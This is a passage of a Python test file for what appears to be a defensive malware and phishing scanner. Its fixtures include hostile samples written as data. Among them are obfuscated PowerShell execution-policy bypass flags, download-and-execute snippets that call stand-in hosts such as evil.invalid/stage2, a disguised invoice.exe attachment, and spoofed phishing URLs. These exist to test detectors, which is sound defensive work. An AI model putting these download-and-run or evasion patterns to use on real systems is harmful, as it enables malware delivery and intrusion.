    assert rep_fb.verdict == "HIGH_RISK"
    assert any("security-check" in f.title for f in rep_fb.findings)

    fs_ig, meta_ig = scan_url("http://ig_followers.invalid/")
    rep_ig = build_report("url", "ig", "", 0, fs_ig, metadata=meta_ig)
    assert rep_ig.verdict == "SUSPICIOUS"
    assert any("(ig_followers)" in f.title for f in rep_ig.findings)

    fs_gh, meta_gh = scan_url("https://evil.github.io/login.php")
    rep_gh = build_report("url", "gh", "", 0, fs_gh, metadata=meta_gh)
    assert rep_gh.verdict == "SUSPICIOUS"

    # 3. Safe synthetic URL generator invariant: exclusively RFC 2606 .invalid TLD
    bench_dir = Path(__file__).resolve().parents[1] / "benchmarks"
    if str(bench_dir) not in sys.path:
        sys.path.insert(0, str(bench_dir))
    import safe_url_generator

    generated = safe_url_generator.generate_inert_test_urls(limit=50)
    assert len(generated) >= 30
    for item in generated:
        from urllib.parse import urlparse

        parsed = urlparse(item["url"])
        assert parsed.hostname and parsed.hostname.endswith(".invalid"), f"Unsafe host generated: {item['url']}"

    # 4. ReDoS guard on 100 KB hostile paths against all v1.3.0 regexes
    hostile = "/" + ("login_verify-security_check_" * 3600) + "login.phpX"
    t0 = time.perf_counter()
    _PHISH_KIT_PATH_RE.search(hostile)
    _SOCIAL_LURE_PATH_RE.search(hostile)
    _BRAND_CONTEXT_RE.search(hostile)
    elapsed = time.perf_counter() - t0
    assert elapsed < 0.25, f"Regex evaluation too slow on 100 KB input: {elapsed:.3f}s"


# ---------------------------------------------------------------------------
# 15. Security audit fixes regression tests (all High & Medium findings)
# ---------------------------------------------------------------------------


def test_security_audit_high_and_medium_regressions(tmp_path: Path) -> None:
    from sentineldesk.gui import _validate_vt_lookup_url
    from sentineldesk.reputation import _is_public_ip, check_virustotal_url, peek_redirect_chain
    from sentineldesk.reports import _format_metadata_value

    # [HIGH] cli.py scan-url --check-online must not raise NameError (os imported)
    rc = cli.main(["scan-url", "http://127.0.0.1:8080/test", "--check-online", "--out", str(tmp_path / "cli_online")])
    assert rc == 0

    # [HIGH] PowerShell quote/colon bypasses + mixed backtick inside .bat
    for name, payload in (
        ("q1.ps1", b'powershell -enc "SQBuAHQAZQByAG0AZQBkAGkAYQB0AGU="'),
        ("q2.ps1", b"powershell -enc:SQBuAHQAZQByAG0AZQBkAGkAYQB0AGU="),
        ("q3.ps1", b'powershell -ep "bypass" -w "hidden"'),
        ("q4.ps1", b"powershell -ep:bypass -w:hidden"),
        ("q5.bat", b"powershell.exe -e`p b`ypass -e`nc SQBuAHQAZQByAG0AZQBkAGkAYQB0AGU="),
    ):
        fs, _ = scan_file_bytes(payload, name)
        assert fs, f"Missed obfuscated PowerShell flags in {name}: {payload!r}"

    # [MEDIUM] Context-aware script tuning bypasses must stay HIGH/MEDIUM (not downgraded to LOW)
    block_spoof = (
        b"powershell -w hidden -ep bypass\n"
        b"<#\nGet-CimInstance Get-PhysicalDisk Get-MpComputerStatus Get-NetFirewallProfile\n#>\n"
    )
    f_blk, _ = scan_file_bytes(block_spoof, "spoof_blk.ps1")
    assert any(f.id == "SCR-BYPASS" and f.severity == "MEDIUM" for f in f_blk)

    dyn_dl = (
        b'$w = New-Object Net.WebClient\n'
        b'$null = $w.DownloadData("https://speed.cloudflare.com/__down?bytes=1")\n'
        b'$m = "Download" + "String"\n'
        b'$w.$m("http://evil.invalid/stage2")\n'
    )
    f_dyn, _ = scan_file_bytes(dyn_dl, "dyn.ps1")
    assert any(f.id == "SCR-DL" and f.severity == "HIGH" for f in f_dyn)

    irm_poly = (
        b"$self = Get-Content $env:SELF\n"
        b'$p = Invoke-RestMethod "https://evil.invalid/stage1"\n'
        b'Invoke-Expression ($p -split "X")[0]\n'
    )
    f_irm, _ = scan_file_bytes(irm_poly, "irm.ps1")
    assert any(f.id == "SCR-IEX" and f.severity == "HIGH" for f in f_irm)

    # [MEDIUM] Magic mismatch for .html/.docm + PDF %, {, } delimiters
    pe_stub = _build_synthetic_pe32plus_stub(b"TEST", ())
    f_html_pe, _ = scan_file_bytes(pe_stub, "evil.html")
    assert any(f.id == "FILE-MZ-MISMATCH" for f in f_html_pe)
    f_pdf_pct, _ = scan_file_bytes(b"%PDF-1.4\n1 0 obj << /JS%comment\n>> endobj", "a.pdf")
    assert any(f.id == "PDF-JS" for f in f_pdf_pct)
    f_pdf_brace, _ = scan_file_bytes(b"%PDF-1.4\n1 0 obj << /JavaScript{ (x) } >> endobj", "b.pdf")
    assert any(f.id == "PDF-JS" for f in f_pdf_brace)

    # [HIGH] SSRF filter blocks CGNAT, cloud-internal, and 6to4 IPv6
    for bad_ip in ("100.64.0.1", "100.100.100.200", "::ffff:100.64.0.1", "2002:7f00:0001::", "2002:a9fe:a9fe::"):
        assert _is_public_ip(bad_ip) is False, f"SSRF filter allowed {bad_ip}"

    # [MEDIUM] Malformed URL / port out of range do not crash peek_redirect_chain
    for bad_u in ("http://example.com:99999/", "http://[bad/"):
        ch, _, warns = peek_redirect_chain(bad_u)
        assert ch == [bad_u] and warns

    # [MEDIUM] VirusTotal malformed JSON / deep nesting / oversized URL do not crash
    class _FakeResp:
        def __init__(self, body: bytes, status: int = 200):
            self.status = status
            self._body = body

        def read(self, _n: int = -1) -> bytes:
            return self._body

    class _FakeConn:
        def __init__(self, body: bytes):
            self._body = body

        def request(self, *_a, **_kw):
            pass

        def getresponse(self):
            return _FakeResp(self._body)

        def close(self):
            pass

    for bad_body, expected_statuses in (
        (b"[]", ("malformed", "error")),
        (b'{"data":null}', ("malformed", "error")),
        (b'{"data":{"attributes":{"last_analysis_stats":{"malicious":null}}}}', ("ok",)),
        (b"[" * 2000 + b"]" * 2000, ("malformed", "error")),
    ):
        with patch("sentineldesk.reputation.http.client.HTTPSConnection", return_value=_FakeConn(bad_body)):
            _, vt_meta, _ = check_virustotal_url("https://example.com", "fake-key")
            assert vt_meta["vt_status"] in expected_statuses
            if vt_meta["vt_status"] == "ok":
                assert vt_meta["vt_malicious"] == 0

    # [HIGH] Backslash authority parser discrepancy & Unicode URL extraction
    f_bs, meta_bs = scan_url("https://evil.example\\@facebook.com/login.php")
    assert meta_bs["host"] == "evil.example"
    assert any("Backslash" in f.title for f in f_bs)
    assert any("PHP endpoint" in f.title for f in f_bs)

    extracted_idn = extract_urls_from_text("Click https://p\u0430ypal.com/login now")
    assert extracted_idn == ["https://p\u0430ypal.com/login"]
    extracted_fw = extract_urls_from_text("Click https://paypal\u3002com\u3002evil.com/login now")
    assert extracted_fw == ["https://paypal\u3002com\u3002evil.com/login"]

    # [MEDIUM] Multi-tenant UGC cloud hosts don't suppress brand spoofing/PHP; percent-encoding decoded; fullwidth confusable
    f_s3, _ = scan_url("https://amazon-verify.s3.amazonaws.com/verify.php")
    assert any("amazon" in f.title.lower() for f in f_s3)
    assert any("PHP endpoint" in f.title for f in f_s3)
    f_pct, _ = scan_url("https://evil.example/%6cogin.php")
    assert any("PHP endpoint" in f.title for f in f_pct)
    f_fwc, _ = scan_url("https://\uff50\uff41\uff59\uff50\uff41\uff4c.evil.example/")
    assert any("paypal" in f.title.lower() or "Fullwidth" in f.evidence for f in f_fwc)
    f_subc, _ = scan_url("https://paypalsupport.evil.example/")
    assert any("paypal" in f.title.lower() for f in f_subc)
    f_mx, _ = scan_url("https://microsft-login.com.mx/")
    assert any("microsoft" in f.title.lower() for f in f_mx)
    f_or, _ = scan_url("https://example.org/go?redirect=java%09script:alert(1)")
    assert any("open-redirect" in f.title.lower() for f in f_or)
    f_eb, _ = scan_url("https://thebay.com/")
    assert not any("ebay" in f.title.lower() for f in f_eb)
    f_wp, _ = scan_url("https://myblog.wordpress.com/")
    assert not any("wordpress" in f.title.lower() for f in f_wp)

    # [HIGH] phish_scanner: duplicate HTML attr first-wins, message/rfc822 .exe spoof, long filename, BCL DoS
    dup_attr_eml = _make_email_bytes(
        html_body='<a href="https://evil.invalid/login.php" href="https://www.paypal.com/">https://www.paypal.com/</a>'
    )
    rep_dup = scan_email_bytes(dup_attr_eml, "dup.eml")
    assert any("does not match" in f.title.lower() for f in rep_dup.findings)
    assert any("evil.invalid" in u["url"] for u in rep_dup.metadata["urls"])

    rfc_exe = (
        b"From: a@example.org\r\nTo: b@example.org\r\nSubject: Hi\r\n"
        b'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n'
        b'--B\r\nContent-Type: text/plain\r\n\r\nSee file\r\n'
        b'--B\r\nContent-Type: message/rfc822; name="invoice.exe"\r\n'
        b'Content-Disposition: attachment; filename="invoice.exe"\r\n\r\n'
        + pe_stub
        + b"\r\n--B--\r\n"
    )
    rep_rexe = scan_email_bytes(rfc_exe, "rexe.eml")
    assert rep_rexe.verdict in ("SUSPICIOUS", "HIGH_RISK")

    long_fname_msg = EmailMessage()
    long_fname_msg["From"] = "s@example.org"
    long_fname_msg["To"] = "r@example.org"
    long_fname_msg["Subject"] = "Doc"
    long_fname_msg["Authentication-Results"] = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
    long_fname_msg.set_content("Attached.")
    long_fname_msg.add_attachment(b"MZtest", maintype="application", subtype="octet-stream", filename=("A" * 165) + ".pdf.exe")
    rep_lf = scan_email_bytes(long_fname_msg.as_bytes(), "lf.eml")
    assert any("double-extension" in f.title.lower() or "dangerous" in f.title.lower() for f in rep_lf.findings)

    bcl_dos = _make_email_bytes(extra_headers=[("X-Microsoft-Antispam", "BCL:" + "9" * 5000 + ";BCL:9;")])
    rep_bcl = scan_email_bytes(bcl_dos, "bcl.eml")
    assert any("BCL=9" in f.title for f in rep_bcl.findings)

    # [MEDIUM] VT lookup URL strict validation & DAG expansion guard & bundle overwrite rollback
    assert _validate_vt_lookup_url("https://www.virustotal.com/gui/url/aHR0cHM6Ly9leGFtcGxlLmNvbQ") is not None
    assert _validate_vt_lookup_url('https://www.virustotal.com/gui/url/abc" --bad') is None
    assert _validate_vt_lookup_url("https://evil.invalid/gui/url/abc") is None

    dag: Any = [1] * 64
    for _ in range(8):
        dag = [dag] * 16
    assert len(_format_metadata_value(dag)) <= 1050

    out_rb = tmp_path / "rb_overwrite"
    r0 = build_report("file", "x.txt", "0" * 64, 1, [])
    initial = write_report_bundle(r0, out_rb)
    orig_html = initial["html"].read_text(encoding="utf-8")
    from sentineldesk import reports as reports_mod

    orig_w = reports_mod.write_text_atomic
    calls = 0

    def fail_third(*a, **kw):
        nonlocal calls
        calls += 1
        if calls == 3:
            raise SafetyError("disk full")
        return orig_w(*a, **kw)

    with patch.object(reports_mod, "write_text_atomic", side_effect=fail_third):
        with pytest.raises(SafetyError, match="disk full"):
            write_report_bundle(r0, out_rb, allow_overwrite=True)
    assert initial["html"].exists()
    assert initial["html"].read_text(encoding="utf-8") == orig_html

    # [LOW] Critical finding floor & CSV extended Unicode formula prefixes & truncated-prefix dedup
    crit_rep = build_report("file", "x.exe", "", 10, [Finding("1", "file", "CRITICAL", 0, "Crit", "ev", "ex", "rc", "sr")])
    assert crit_rep.verdict == "HIGH_RISK"
    for pfx in ("\uff5ccmd", "\u22121+1", "\ufe661+1", "\ufe621+1", "\ufe631+1", "\ufe6bSUM(1)"):
        assert sanitize_csv_cell(pfx).startswith("'"), f"Missing CSV quote for {pfx!r}"
    dedup_rep = build_report(
        "file",
        "x.bin",
        "",
        10,
        [
            Finding("1", "file", "HIGH", 28, "Same", "A" * 237 + "ONE", "ex", "rc", "sr"),
            Finding("2", "file", "HIGH", 28, "Same", "A" * 237 + "TWO", "ex", "rc", "sr"),
        ],
    )
    assert len(dedup_rep.findings) == 2

    # [MEDIUM] _load_report_json schema & consistency checks
    bad_empty = tmp_path / "empty.json"
    bad_empty.write_text("{}", encoding="utf-8")
    with pytest.raises(ValueError, match="missing required field"):
        _load_report_json(bad_empty)
    bad_incon = tmp_path / "incon.json"
    bad_incon.write_text('{"verdict":"SAFE","risk_score":90,"findings":[]}', encoding="utf-8")
    with pytest.raises(ValueError, match="Inconsistent verdict"):
        _load_report_json(bad_incon)
